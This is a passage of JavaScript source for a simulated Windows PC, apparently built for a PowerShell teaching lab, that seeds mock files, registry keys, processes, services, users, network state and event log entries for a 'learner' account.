// The pretend Windows 11 PC: file system, registry, processes, services, users, network, events.
import { PSError } from './ps.js';

const MIN = 6e4, HR = 36e5, DAY = 864e5;
const now = () => Date.now();
class CIMap { constructor() { this.m = new Map(); this.names = new Map(); } get(k) { return this.m.get(k.toLowerCase()); } set(k, v, nice) { const l = k.toLowerCase(); this.m.set(l, v); if (!this.names.has(l)) this.names.set(l, nice || k); return this; } delete(k) { this.names.delete(k.toLowerCase()); return this.m.delete(k.toLowerCase()); } entries() { return [...this.m].map(([k, v]) => [this.names.get(k), v]).sort((a, b) => a[0].localeCompare(b[0])); } }

// Deterministic pseudo-hash so Get-FileHash behaves like the real thing (same content, same hash).
export function hash(str, len) { let out = ''; for (let r = 0; out.length < len; r++) { let h = 2166136261 ^ (r * 0x9e3779b9); for (let i = 0; i < str.length; i++) { h ^= str.charCodeAt(i); h = Math.imul(h, 16777619); } h ^= h >>> 13; h = Math.imul(h, 0x5bd1e995); h ^= h >>> 15; out += (h >>> 0).toString(16).padStart(8, '0'); } return out.slice(0, len).toUpperCase(); }

export class World {
  constructor() {
    this.host = 'LAB-PC'; this.user = 'learner'; this.sid = 'S-1-5-21-3623811015-3361044348-30300820';
    this.admin = false; this.cwd = 'C:\\Users\\learner'; this.stack = []; this.boot = now() - 2 * DAY - 5 * HR;
    this.policies = { MachinePolicy: 'Undefined', UserPolicy: 'Undefined', Process: 'Undefined', CurrentUser: 'Undefined', LocalMachine: 'Undefined' };
    this.env = new CIMap();
    for (const [k, v] of Object.entries({ APPDATA: 'C:\\Users\\learner\\AppData\\Roaming', COMPUTERNAME: this.host, HOMEPATH: '\\Users\\learner', LOCALAPPDATA: 'C:\\Users\\learner\\AppData\\Local', NUMBER_OF_PROCESSORS: '8', OS: 'Windows_NT', Path: 'C:\\Windows\\system32;C:\\Windows;C:\\Windows\\System32\\Wbem;C:\\Windows\\System32\\OpenSSH\\;C:\\Program Files\\PowerShell\\7\\;C:\\Users\\learner\\AppData\\Local\\Microsoft\\WindowsApps', PROCESSOR_ARCHITECTURE: 'AMD64', ProgramData: 'C:\\ProgramData', ProgramFiles: 'C:\\Program Files', 'ProgramFiles(x86)': 'C:\\Program Files (x86)', PSModulePath: 'C:\\Users\\learner\\Documents\\PowerShell\\Modules;C:\\Program Files\\PowerShell\\Modules;c:\\program files\\powershell\\7\\Modules', PUBLIC: 'C:\\Users\\Public', SystemDrive: 'C:', SystemRoot: 'C:\\Windows', TEMP: 'C:\\Users\\learner\\AppData\\Local\\Temp', TMP: 'C:\\Users\\learner\\AppData\\Local\\Temp', USERNAME: 'learner', USERPROFILE: 'C:\\Users\\learner', windir: 'C:\\Windows' })) this.env.set(k, v);
    this.fs = { n: 'C:\\', d: new Map(), m: new Date(this.boot - 90 * DAY) };
    this.reg = { HKLM: { n: 'HKEY_LOCAL_MACHINE', d: new Map(), v: new Map() }, HKCU: { n: 'HKEY_CURRENT_USER', d: new Map(), v: new Map() } };
    this.seedFiles(); this.seedReg(); this.seedSystem();
  }
  // ---- paths
  resolve(p) {
    p = String(p).trim().replace(/^Microsoft\.PowerShell\.Core\\/i, '').replace(/^FileSystem::/i, '').replace(/^Registry::/i, '').replace(/\//g, '\\');
    p = p.replace(/^HKEY_LOCAL_MACHINE/i, 'HKLM:').replace(/^HKEY_CURRENT_USER/i, 'HKCU:').replace(/^(HKLM|HKCU)\\/i, '$1:\\');
    if (/^~(\\|$)/.test(p)) p = 'C:\\Users\\learner' + p.slice(1);
    const cd = this.split(this.cwd); let m = /^([A-Za-z]+):(.*)$/.exec(p), drive, rest;
    if (m) { drive = m[1].toUpperCase(); rest = m[2]; if (!rest.startsWith('\\') && drive === cd.drive) rest = cd.parts.join('\\') + '\\' + rest; }
    else { drive = cd.drive; rest = p.startsWith('\\') ? p : cd.parts.join('\\') + '\\' + p; }
    const parts = []; for (const x of rest.split('\\')) { if (!x || x === '.') continue; if (x === '..') parts.pop(); else parts.push(x); }
    if (drive === 'ENV') return { prov: 'env', drive: 'Env', parts, full: 'Env:\\' + parts.join('\\') };
    if (drive === 'HKLM' || drive === 'HKCU') return { prov: 'reg', drive, parts, full: `${drive}:\\${parts.join('\\')}` };
    if (drive !== 'C') throw new PSError(`Cannot find drive. A drive with the name '${m ? m[1] : drive}' does not exist.`, '', 'DriveNotFound');
    return { prov: 'fs', drive, parts, full: `C:\\${parts.join('\\')}` };
  }
  split(full) { const i = full.indexOf(':'); return { drive: full.slice(0, i).toUpperCase(), parts: full.slice(i + 1).split('\\').filter(Boolean) }; }
  root(r) { return r.prov === 'fs' ? this.fs : this.reg[r.drive]; }
  find(p) { let r; try { r = typeof p === 'string' ? this.resolve(p) : p; } catch { return null; } if (r.prov === 'env') return null; let n = this.root(r); for (const x of r.parts) { n = n?.d?.get(x.toLowerCase()); if (!n) return null; } return n; }
  nice(r) { let n = this.root(r); const out = []; for (const x of r.parts) { n = n?.d?.get(x.toLowerCase()); out.push(n ? n.n : x); } return `${r.drive}:\\${out.join('\\')}`; }
  // expand wildcards: [{node, path}]
  glob(p) {
    const r = this.resolve(p); if (r.prov === 'env') return [];
    let cur = [{ node: this.root(r), path: r.drive + ':' }];
    for (const x of r.parts) { const w = /[*?]/.test(x) ? new RegExp('^' + x.replace(/[.+^${}()|[\]\\]/g, '\\$&').replace(/\*/g, '.*').replace(/\?/g, '.') + '$', 'i') : null; cur = cur.flatMap(({ node, path }) => !node.d ? [] : w ? [...node.d.values()].filter(c => w.test(c.n)).map(c => ({ node: c, path: path + '\\' + c.n })) : node.d.has(x.toLowerCase()) ? [{ node: node.d.get(x.toLowerCase()), path: path + '\\' + node.d.get(x.toLowerCase()).n }] : []); }
    return cur.map(c => ({ ...c, path: c.path.endsWith(':') ? c.path + '\\' : c.path }));
  }
  guard(r) {
    if (this.admin) return; const f = r.full.toLowerCase();
    if (r.drive === 'HKLM') throw new PSError('Requested registry access is not allowed.', '', 'PermissionDenied');
    if (/^c:\\(windows|program files|program files \(x86\)|users\\administrator)(\\|$)/.test(f) || /^c:\\[^\\]*$/.test(f)) throw new PSError(`Access to the path '${r.full}' is denied.`, '', 'UnauthorizedAccess');
  }
  parent(r, make) { let n = this.root(r); for (const x of r.parts.slice(0, -1)) { let c = n.d?.get(x.toLowerCase()); if (!c) { if (!make) return null; c = { n: x, d: new Map(), m: new Date(), ...(r.prov === 'reg' ? { v: new Map() } : {}) }; n.d.set(x.toLowerCase(), c); } n = c; } return n.d ? n : null; }
  write(p, text, append = false, stream) {
    const r = this.resolve(p); this.guard(r); const par = this.parent(r);
    if (!par || r.prov !== 'fs') throw new PSError(`Could not find a part of the path '${r.full}'.`, '', 'FileOpenFailure');
    const name = r.parts.at(-1); let n = par.d.get(name.toLowerCase());
    if (n?.d) throw new PSError(`Access to the path '${r.full}' is denied.`, '', 'UnauthorizedAccess');
    if (n?.ro) throw new PSError(`Access to the path '${r.full}' is denied.`, '', 'UnauthorizedAccess');
    if (!n) { n = { n: name, c: '', m: new Date(), k: new Date(), own: this.user }; par.d.set(name.toLowerCase(), n); }
    if (stream) (n.ads ||= {})[stream] = append ? (n.ads[stream] || '') + text : text; else { n.c = append ? n.c + text : text; delete n.size; }
    n.m = new Date(); return n;
  }
  size(n) { return n.size ?? new TextEncoder().encode(n.c || '').length; }
  put(path, c, o = {}) { const r = this.resolve(path), par = this.parent(r, true), name = r.parts.at(-1); const n = { n: name, m: new Date(now() - (o.age ?? 30) * DAY), ...o }; if (c === null) n.d = new Map(); else n.c = c; n.k = new Date(n.m - DAY); par.d.set(name.toLowerCase(), n); return n; }
  key(path, vals = {}) { const r = this.resolve(path); r.parts.push('_'); const k = this.parent(r, true); for (const [n, v] of Object.entries(vals)) k.v.set(n.toLowerCase(), { n, v, t: typeof v === 'number' ? 'DWord' : 'String' }); return k; }
  policy() { for (const s of ['MachinePolicy', 'UserPolicy', 'Process', 'CurrentUser', 'LocalMachine']) if (this.policies[s] !== 'Undefined') return this.policies[s]; return 'Restricted'; }

  seedFiles() {
    const H = 'C:\\Users\\learner', p = (a, b, c) => this.put(a, b, c);
    for (const d of ['Contacts', 'Desktop', 'Documents', 'Downloads', 'Favorites', 'Links', 'Music', 'OneDrive', 'Pictures', 'Videos', 'AppData\\Local\\Temp', 'AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup']) p(`${H}\\${d}`, null, { age: 60, h: d.startsWith('AppData') ? undefined : false });
    this.find(H + '\\AppData').h = true;
    p('C:\\Users\\Public', null); p('C:\\Users\\Administrator', null, { deny: true }); p('C:\\Users\\Default', null, { h: true });
    p(`${H}\\Documents\\notes.txt`, 'Windows keeps user files under C:\\Users.\nTODO: learn the pipeline\nTODO: practise Get-Help\nPowerShell passes objects, not text.\n', { age: 3 });
    p(`${H}\\Documents\\budget.csv`, 'Month,Category,Amount\nJan,Rent,900\nJan,Food,310\nJan,Games,60\nFeb,Rent,900\nFeb,Food,285\nFeb,Games,25\nMar,Rent,900\nMar,Food,342\nMar,Games,0\n', { age: 9 });
    p(`${H}\\Documents\\report-draft.docx`, 'PK..', { size: 48213, age: 12 });
    p(`${H}\\Documents\\Projects\\site\\index.html`, '<!doctype html>\n<title>My site</title>\n', { age: 20 });
    p(`${H}\\Documents\\Projects\\site\\style.css`, 'body { margin: 0 }\n', { age: 20 });
    p(`${H}\\Documents\\Projects\\hello.ps1`, 'param([string]$Name = "world")\n"Hello, $Name!"\n', { age: 2 });
    p(`${H}\\Downloads\\setup-tool.exe`, 'MZ setup', { size: 8455168, age: 1, ads: { 'Zone.Identifier': '[ZoneTransfer]\nZoneId=3\nHostUrl=https://downloads.example.com/setup-tool.exe' }, sig: 'NotSigned' });
    p(`${H}\\Downloads\\cleanup.ps1`, 'Get-ChildItem $env:TEMP | Measure-Object | Select-Object -ExpandProperty Count\n', { age: 1, ads: { 'Zone.Identifier': '[ZoneTransfer]\nZoneId=3\nHostUrl=https://scripts.example.com/cleanup.ps1' } });
    p(`${H}\\Downloads\\holiday.zip`, 'PK', { size: 157286400, age: 40 }); p(`${H}\\Downloads\\win11.iso`, 'ISO', { size: 6227702579, age: 70 });
    p(`${H}\\Downloads\\invoice.pdf`, '%PDF-1.7', { size: 91224, age: 5 }); p(`${H}\\Downloads\\old-driver.zip`, 'PK', { size: 73400320, age: 200 });
    for (let i = 1; i <= 6; i++) p(`${H}\\Pictures\\IMG_00${i}.jpg`, 'JFIF' + i, { size: 2100000 + i * 137911, age: 30 + i });
    for (const [n, s] of [['a1.tmp', 12000], ['a2.tmp', 90211], ['install.log', 4210], ['~cache.tmp', 5242880]]) p(`${H}\\AppData\\Local\\Temp\\${n}`, n, { size: s, age: 8 });
    const S = 'C:\\Windows\\System32';
    for (const [n, s] of [['cmd.exe', 331776], ['notepad.exe', 360448], ['svchost.exe', 79920], ['lsass.exe', 83280], ['services.exe', 798096], ['ntoskrnl.exe', 12189696], ['ntdll.dll', 2505112], ['kernel32.dll', 836720], ['winlogon.exe', 991232], ['wininit.exe', 509352], ['smss.exe', 193984], ['csrss.exe', 38224], ['taskmgr.exe', 5230592], ['reg.exe', 98304], ['sc.exe', 98304], ['certutil.exe', 1728512], ['whoami.exe', 94208], ['netstat.exe', 65536], ['ipconfig.exe', 69632], ['conhost.exe', 1212416], ['sethc.exe', 110592], ['user32.dll', 1802752]]) p(`${S}\\${n}`, 'MZ' + n, { size: s, age: 45, sig: 'Valid', own: 'NT SERVICE\\TrustedInstaller' });
    p('C:\\Windows\\explorer.exe', 'MZexplorer', { size: 5698440, age: 45, sig: 'Valid', own: 'NT SERVICE\\TrustedInstaller' });
    p(`${S}\\drivers\\etc\\hosts`, '# Copyright (c) 1993-2009 Microsoft Corp.\n#\n# This is a sample HOSTS file used by Microsoft TCP/IP for Windows.\n#\n#\t127.0.0.1       localhost\n#\t::1             localhost\n', { age: 90 });
    for (const f of ['SAM', 'SECURITY', 'SOFTWARE', 'SYSTEM', 'DEFAULT']) p(`${S}\\config\\${f}`, 'regf' + f, { size: 131072 * (f.length + 2), age: 0, deny: true });
    for (const f of ['Application', 'Security', 'System', 'Microsoft-Windows-PowerShell%4Operational']) p(`${S}\\winevt\\Logs\\${f}.evtx`, 'ElfFile', { size: 20975616, age: 0, deny: true });
    p(`${S}\\WindowsPowerShell\\v1.0\\powershell.exe`, 'MZpowershell', { size: 454656, age: 45, sig: 'Valid' });
    p('C:\\Windows\\Temp', null); p('C:\\Windows\\Prefetch', null); p('C:\\Windows\\WinSxS', null); p('C:\\Windows\\SysWOW64\\cmd.exe', 'MZcmd32', { size: 245760, sig: 'Valid' }); p('C:\\Windows\\Minidump\\121426-9812-01.dmp', 'PAGEDU64', { size: 2193408, age: 14 });
    p('C:\\Program Files\\PowerShell\\7\\pwsh.exe', 'MZpwsh', { size: 301088, sig: 'Valid' }); p('C:\\Program Files\\Windows Defender\\MsMpEng.exe', 'MZdef', { size: 133592, sig: 'Valid' }); p('C:\\Program Files\\Git\\bin\\git.exe', 'MZgit', { size: 45584, sig: 'Valid' });
    p('C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe', 'MZedge', { size: 4523560, sig: 'Valid' });
    p('C:\\ProgramData\\Microsoft\\Windows Defender', null); this.find('C:\\ProgramData').h = true;
    p('C:\\pagefile.sys', '', { size: 5100273664, h: true, sys: true }); p('C:\\hiberfil.sys', '', { size: 6816579584, h: true, sys: true });
    p('C:\\Lab\\logs\\app.log', Array.from({ length: 40 }, (_, i) => `2026-01-${String(1 + i / 4 | 0).padStart(2, '0')} 0${i % 9}:1${i % 6}:00 ${i % 7 === 3 ? 'ERROR' : i % 5 === 2 ? 'WARN' : 'INFO'} ${i % 7 === 3 ? 'Connection to 10.0.0.' + (5 + i % 3) + ' refused' : i % 5 === 2 ? 'Slow response (' + (900 + i * 13) + ' ms)' : 'Request served'}`).join('\n') + '\n', { age: 1 });
    p('C:\\Lab\\servers.txt', 'web01\nweb02\ndb01\nfiles01\n', { age: 6 });
  }
  seedReg() {
    const CV = 'HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion';
    this.key('HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion', { ProductName: 'Windows 10 Pro', DisplayVersion: '25H2', CurrentBuild: '26200', UBR: 7171, EditionID: 'Professional', RegisteredOwner: 'learner' });
    this.key(CV + '\\Run', { SecurityHealth: '%windir%\\system32\\SecurityHealthSystray.exe' }); this.key(CV + '\\RunOnce'); this.key(CV + '\\Policies\\System', { EnableLUA: 1, ConsentPromptBehaviorAdmin: 5, PromptOnSecureDesktop: 1 });
    this.key(CV + '\\Uninstall\\Git_is1', { DisplayName: 'Git', DisplayVersion: '2.51.0', Publisher: 'The Git Development Community' }); this.key(CV + '\\Uninstall\\7-Zip', { DisplayName: '7-Zip 25.01 (x64)', DisplayVersion: '25.01', Publisher: 'Igor Pavlov' });
    this.key('HKLM:\\SYSTEM\\CurrentControlSet\\Control\\Lsa', { RunAsPPL: 1, LmCompatibilityLevel: 3 }); this.key('HKLM:\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server', { fDenyTSConnections: 1 });
    this.key('HKLM:\\SYSTEM\\CurrentControlSet\\Services\\Spooler', { ImagePath: '%SystemRoot%\\System32\\spoolsv.exe', Start: 2, ObjectName: 'LocalSystem' });
    this.key('HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows'); this.key('HKLM:\\SAM'); this.key('HKLM:\\SECURITY'); this.key('HKLM:\\HARDWARE\\DESCRIPTION\\System\\BIOS', { SystemManufacturer: 'WinLab', SystemProductName: 'Simulated PC' });
    const CU = 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion';
    this.key(CU + '\\Run', { OneDrive: '"C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe" /background' }); this.key(CU + '\\RunOnce'); this.key(CU + '\\Explorer\\Advanced', { Hidden: 2, HideFileExt: 1, TaskbarAl: 1, ShowTaskViewButton: 1 }); this.key(CU + '\\Themes\\Personalize', { AppsUseLightTheme: 1, SystemUsesLightTheme: 1 });
    this.key('HKCU:\\Environment', { TEMP: '%USERPROFILE%\\AppData\\Local\\Temp' }); this.key('HKCU:\\Control Panel\\Desktop', { WallPaper: 'C:\\Windows\\Web\\Wallpaper\\Windows\\img0.jpg' }); this.key('HKCU:\\Console');
  }
  seedSystem() {
    const S = 'C:\\Windows\\System32\\';
    this.procs = []; const P = (id, n, par, ws, cpu, path, user = 'SYSTEM', cl) => this.procs.push({ id, n, par, ws: ws * 1048576, cpu, path, user, cl: cl || path || '', start: new Date(user === 'learner' ? now() - 3 * HR - id * 900 : this.boot + id * 10) });
    P(0, 'Idle', 0, 0.01, 0, ''); P(4, 'System', 0, 0.2, 412.5, ''); P(148, 'Registry', 4, 78, 3.1, ''); P(564, 'smss', 4, 1.2, .1, S + 'smss.exe'); P(772, 'csrss', 764, 5.9, 4.2, S + 'csrss.exe'); P(864, 'wininit', 764, 6.7, .1, S + 'wininit.exe'); P(872, 'csrss', 856, 6.1, 21.8, S + 'csrss.exe'); P(944, 'winlogon', 856, 12.3, .4, S + 'winlogon.exe');
    P(1008, 'services', 864, 10.8, 18.6, S + 'services.exe'); P(1028, 'lsass', 864, 26.4, 12.9, S + 'lsass.exe');
    P(1160, 'svchost', 1008, 34.1, 9.7, S + 'svchost.exe', 'SYSTEM', S + 'svchost.exe -k DcomLaunch -p'); P(1284, 'svchost', 1008, 17.2, 14.2, S + 'svchost.exe', 'NETWORK SERVICE', S + 'svchost.exe -k RPCSS -p'); P(1720, 'svchost', 1008, 11.5, 2.9, S + 'svchost.exe', 'NETWORK SERVICE', S + 'svchost.exe -k NetworkService -p -s Dnscache'); P(1896, 'svchost', 1008, 58.8, 88.1, S + 'svchost.exe', 'SYSTEM', S + 'svchost.exe -k netsvcs -p -s wuauserv'); P(2012, 'svchost', 1008, 23.7, 7.3, S + 'svchost.exe', 'LOCAL SERVICE', S + 'svchost.exe -k LocalServiceNetworkRestricted -p -s EventLog');
    P(2440, 'spoolsv', 1008, 14.6, .5, S + 'spoolsv.exe'); P(3112, 'MsMpEng', 1008, 246.3, 655.4, 'C:\\Program Files\\Windows Defender\\MsMpEng.exe'); P(3380, 'dwm', 944, 121.9, 301.7, S + 'dwm.exe', 'DWM-1');
    P(5204, 'explorer', 5180, 214.5, 96.2, 'C:\\Windows\\explorer.exe', 'learner'); P(5620, 'SearchHost', 1160, 188.2, 11.6, 'C:\\Windows\\SystemApps\\SearchHost.exe', 'learner'); P(6016, 'OneDrive', 5204, 91.4, 8.4, 'C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe', 'learner');
    P(6632, 'msedge', 5204, 312.8, 141.9, 'C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe', 'learner'); P(6740, 'msedge', 6632, 176.3, 45.3, 'C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe', 'learner'); P(6812, 'msedge', 6632, 402.1, 212.6, 'C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe', 'learner');
    P(7100, 'notepad', 5204, 42.7, .8, S + 'notepad.exe', 'learner'); P(7304, 'WindowsTerminal', 5204, 104.4, 6.9, 'C:\\Program Files\\WindowsApps\\Microsoft.WindowsTerminal\\WindowsTerminal.exe', 'learner'); P(7412, 'pwsh', 7304, 98.6, 2.7, 'C:\\Program Files\\PowerShell\\7\\pwsh.exe', 'learner');
    const s = (n, dn, st, start, acct, path, pid) => ({ n, dn, st, start, acct, path, pid });
    this.services = [
      s('BITS', 'Background Intelligent Transfer Service', 'Stopped', 'Manual', 'LocalSystem', S + 'svchost.exe -k netsvcs -p'), s('Dhcp', 'DHCP Client', 'Running', 'Automatic', 'NT Authority\\LocalService', S + 'svchost.exe -k LocalServiceNetworkRestricted -p', 2012), s('Dnscache', 'DNS Client', 'Running', 'Automatic', 'NT AUTHORITY\\NetworkService', S + 'svchost.exe -k NetworkService -p', 1720), s('EventLog', 'Windows Event Log', 'Running', 'Automatic', 'NT AUTHORITY\\LocalService', S + 'svchost.exe -k LocalServiceNetworkRestricted -p', 2012),
      s('LanmanServer', 'Server', 'Running', 'Automatic', 'LocalSystem', S + 'svchost.exe -k netsvcs -p', 1896), s('LanmanWorkstation', 'Workstation', 'Running', 'Automatic', 'NT AUTHORITY\\NetworkService', S + 'svchost.exe -k NetworkService -p', 1720), s('mpssvc', 'Windows Defender Firewall', 'Running', 'Automatic', 'NT Authority\\LocalService', S + 'svchost.exe -k LocalServiceNoNetworkFirewall -p', 2012), s('RemoteRegistry', 'Remote Registry', 'Stopped', 'Disabled', 'NT AUTHORITY\\LocalService', S + 'svchost.exe -k localService -p'),
      s('RpcSs', 'Remote Procedure Call (RPC)', 'Running', 'Automatic', 'NT AUTHORITY\\NetworkService', S + 'svchost.exe -k rpcss -p', 1284), s('Schedule', 'Task Scheduler', 'Running', 'Automatic', 'LocalSystem', S + 'svchost.exe -k netsvcs -p', 1896), s('Spooler', 'Print Spooler', 'Running', 'Automatic', 'LocalSystem', S + 'spoolsv.exe', 2440), s('sshd', 'OpenSSH SSH Server', 'Stopped', 'Manual', 'LocalSystem', S + 'OpenSSH\\sshd.exe'), s('TermService', 'Remote Desktop Services', 'Stopped', 'Manual', 'NT Authority\\NetworkService', S + 'svchost.exe -k NetworkService'), s('W32Time', 'Windows Time', 'Stopped', 'Manual', 'NT AUTHORITY\\LocalService', S + 'svchost.exe -k LocalService'), s('WinDefend', 'Microsoft Defender Antivirus Service', 'Running', 'Automatic', 'LocalSystem', '"C:\\Program Files\\Windows Defender\\MsMpEng.exe"', 3112), s('WinRM', 'Windows Remote Management (WS-Management)', 'Stopped', 'Manual', 'NT AUTHORITY\\NetworkService', S + 'svchost.exe -k NetworkService -p'), s('WSearch', 'Windows Search', 'Running', 'Automatic', 'LocalSystem', S + 'SearchIndexer.exe /Embedding', 1896), s('wuauserv', 'Windows Update', 'Running', 'Manual', 'LocalSystem', S + 'svchost.exe -k netsvcs -p', 1896)];
    const L = 'learner';
    this.users = [{ n: 'Administrator', on: false, rid: 500, desc: 'Built-in account for administering the computer/domain' }, { n: 'DefaultAccount', on: false, rid: 503, desc: 'A user account managed by the system.' }, { n: 'Guest', on: false, rid: 501, desc: 'Built-in account for guest access to the computer/domain' }, { n: L, on: true, rid: 1001, desc: '', last: now() - 3 * HR }, { n: 'WDAGUtilityAccount', on: false, rid: 504, desc: 'A user account managed and used by the system for Windows Defender Application Guard scenarios.' }];
    this.groups = [{ n: 'Administrators', m: ['Administrator', L], rid: 544, desc: 'Administrators have complete and unrestricted access to the computer/domain' }, { n: 'Event Log Readers', m: [], rid: 573, desc: 'Members of this group can read event logs from local machine' }, { n: 'Guests', m: ['Guest'], rid: 546, desc: 'Guests have the same access as members of the Users group by default' }, { n: 'Remote Desktop Users', m: [], rid: 555, desc: 'Members in this group are granted the right to logon remotely' }, { n: 'Users', m: [L], rid: 545, desc: 'Users are prevented from making accidental or intentional system-wide changes' }];
    this.tasks = [{ n: 'Defrag', path: '\\Microsoft\\Windows\\Defrag\\', st: 'Ready', exe: '%windir%\\system32\\defrag.exe', args: '-c -h -o', user: 'SYSTEM', trig: 'Weekly' }, { n: 'GoogleUpdaterTask', path: '\\', st: 'Ready', exe: '"C:\\Program Files (x86)\\Google\\Update\\updater.exe"', args: '--wake', user: 'SYSTEM', trig: 'Daily' }, { n: 'OneDrive Standalone Update Task', path: '\\', st: 'Ready', exe: '%localappdata%\\Microsoft\\OneDrive\\OneDriveStandaloneUpdater.exe', args: '', user: L, trig: 'Daily' }, { n: 'Scheduled Start', path: '\\Microsoft\\Windows\\WindowsUpdate\\', st: 'Ready', exe: 'C:\\Windows\\system32\\sc.exe', args: 'start wuauserv', user: 'SYSTEM', trig: 'Once' }, { n: 'SilentCleanup', path: '\\Microsoft\\Windows\\DiskCleanup\\', st: 'Ready', exe: '%windir%\\system32\\cleanmgr.exe', args: '/autoclean /d %systemdrive%', user: 'Users', trig: 'Daily' }];
    this.tcp = [['0.0.0.0', 135, '0.0.0.0', 0, 'Listen', 1284], ['0.0.0.0', 445, '0.0.0.0', 0, 'Listen', 4], ['0.0.0.0', 5040, '0.0.0.0', 0, 'Listen', 2012], ['192.168.1.42', 139, '0.0.0.0', 0, 'Listen', 4], ['192.168.1.42', 51022, '20.190.160.14', 443, 'Established', 6016], ['192.168.1.42', 51344, '140.82.121.4', 443, 'Established', 6812], ['192.168.1.42', 51350, '142.250.74.110', 443, 'Established', 6812], ['192.168.1.42', 51362, '93.184.215.14', 443, 'TimeWait', 0]].map(([la, lp, ra, rp, st, pid]) => ({ la, lp, ra, rp, st, pid }));
    this.dns = { 'example.com': '93.184.215.14', 'www.example.com': '93.184.215.14', 'github.com': '140.82.121.4', 'microsoft.com': '13.107.246.45', 'www.microsoft.com': '23.62.45.11', 'google.com': '142.250.74.110', 'localhost': '127.0.0.1', 'router': '192.168.1.1', 'lab-pc': '192.168.1.42' };
    this.fw = { Domain: true, Private: true, Public: true };
    this.rules = [{ n: 'CoreNet-DHCP-In', dn: 'Core Networking - DHCP (DHCP-In)', on: true, dir: 'Inbound', act: 'Allow', port: 68, proto: 'UDP' }, { n: 'FPS-SMB-In-TCP', dn: 'File and Printer Sharing (SMB-In)', on: false, dir: 'Inbound', act: 'Allow', port: 445, proto: 'TCP' }, { n: 'RemoteDesktop-UserMode-In-TCP', dn: 'Remote Desktop - User Mode (TCP-In)', on: false, dir: 'Inbound', act: 'Allow', port: 3389, proto: 'TCP' }, { n: 'OpenSSH-Server-In-TCP', dn: 'OpenSSH SSH Server (sshd)', on: false, dir: 'Inbound', act: 'Allow', port: 22, proto: 'TCP' }, { n: 'CoreNet-DNS-Out-UDP', dn: 'Core Networking - DNS (UDP-Out)', on: true, dir: 'Outbound', act: 'Allow', port: 53, proto: 'UDP' }];
    this.mp = { rt: true, tamper: true, excl: [], pua: 1, cfa: 0, sig: now() - 6 * HR, scan: now() - 30 * HR, threats: [], asr: {} };
    this.apps = [['7-Zip 25.01 (x64)', '7zip.7zip', '25.01', ''], ['Git', 'Git.Git', '2.51.0', '2.52.0'], ['Microsoft Edge', 'Microsoft.Edge', '142.0.3595.65', ''], ['PowerShell 7-x64', 'Microsoft.PowerShell', '7.5.4.0', ''], ['Windows Terminal', 'Microsoft.WindowsTerminal', '1.23.12811.0', '']].map(([n, id, v, up]) => ({ n, id, v, up }));
    this.catalog = [['Visual Studio Code', 'Microsoft.VisualStudioCode', '1.106.0'], ['VLC media player', 'VideoLAN.VLC', '3.0.21'], ['Python 3.13', 'Python.Python.3.13', '3.13.9'], ['Sysinternals Suite', 'Microsoft.Sysinternals.Suite', '2025-10'], ['Wireshark', 'WiresharkFoundation.Wireshark', '4.6.0'], ['PowerToys', 'Microsoft.PowerToys', '0.95.1'], ['Node.js', 'OpenJS.NodeJS.LTS', '24.11.0'], ['Mozilla Firefox', 'Mozilla.Firefox', '145.0'], ['Notepad++', 'Notepad++.Notepad++', '8.8.7'], ['Process Explorer', 'Microsoft.Sysinternals.ProcessExplorer', '17.06']].map(([n, id, v]) => ({ n, id, v }));
    this.features = { 'Microsoft-Windows-Subsystem-Linux': 'Disabled', VirtualMachinePlatform: 'Disabled', 'Microsoft-Hyper-V-All': 'Disabled', SMB1Protocol: 'Disabled', 'Containers-DisposableClientVM': 'Disabled', TelnetClient: 'Disabled', 'NetFx3': 'Disabled' };
    this.hotfix = [['KB5054156', 'Update', 60], ['KB5068861', 'Security Update', 34], ['KB5072033', 'Security Update', 9]].map(([id, t, a]) => ({ id, t, when: new Date(now() - a * DAY) }));
    this.bitlocker = false; this.corrupt = false; this.sfcRan = false; this.dismRan = false; this.dnsFlushed = false;
    this.events = []; const e = (...a) => this.event(...a);
    e('System', 6005, 'EventLog', 'Information', 'The Event log service was started.', 53 * 60); e('System', 12, 'Microsoft-Windows-Kernel-General', 'Information', 'The operating system started.', 53 * 60 + 1); e('System', 41, 'Microsoft-Windows-Kernel-Power', 'Critical', 'The system has rebooted without cleanly shutting down first. This error could be caused if the system stopped responding, crashed, or lost power unexpectedly.', 14 * 1440); e('System', 1001, 'Microsoft-Windows-WER-SystemErrorReporting', 'Error', 'The computer has rebooted from a bugcheck. The bugcheck was: 0x000000d1 (DRIVER_IRQL_NOT_LESS_OR_EQUAL). A dump was saved in: C:\\Windows\\Minidump\\121426-9812-01.dmp.', 14 * 1440 - 1); e('System', 7036, 'Service Control Manager', 'Information', 'The Windows Update service entered the running state.', 300); e('System', 7031, 'Service Control Manager', 'Error', 'The Print Spooler service terminated unexpectedly. It has done this 1 time(s).', 1700); e('System', 19, 'Microsoft-Windows-WindowsUpdateClient', 'Information', 'Installation Successful: Windows successfully installed the following update: KB5072033', 9 * 1440); e('System', 10016, 'Microsoft-Windows-DistributedCOM', 'Warning', 'The application-specific permission settings do not grant Local Activation permission for the COM Server application.', 180);
    e('Application', 1000, 'Application Error', 'Error', 'Faulting application name: oldgame.exe, version: 1.0.0.0, faulting module name: ntdll.dll, exception code: 0xc0000005', 2200); e('Application', 1026, '.NET Runtime', 'Error', 'Application: SyncTool.exe. The process was terminated due to an unhandled exception.', 900); e('Application', 11707, 'MsiInstaller', 'Information', 'Product: PowerShell 7-x64 -- Installation completed successfully.', 4000);
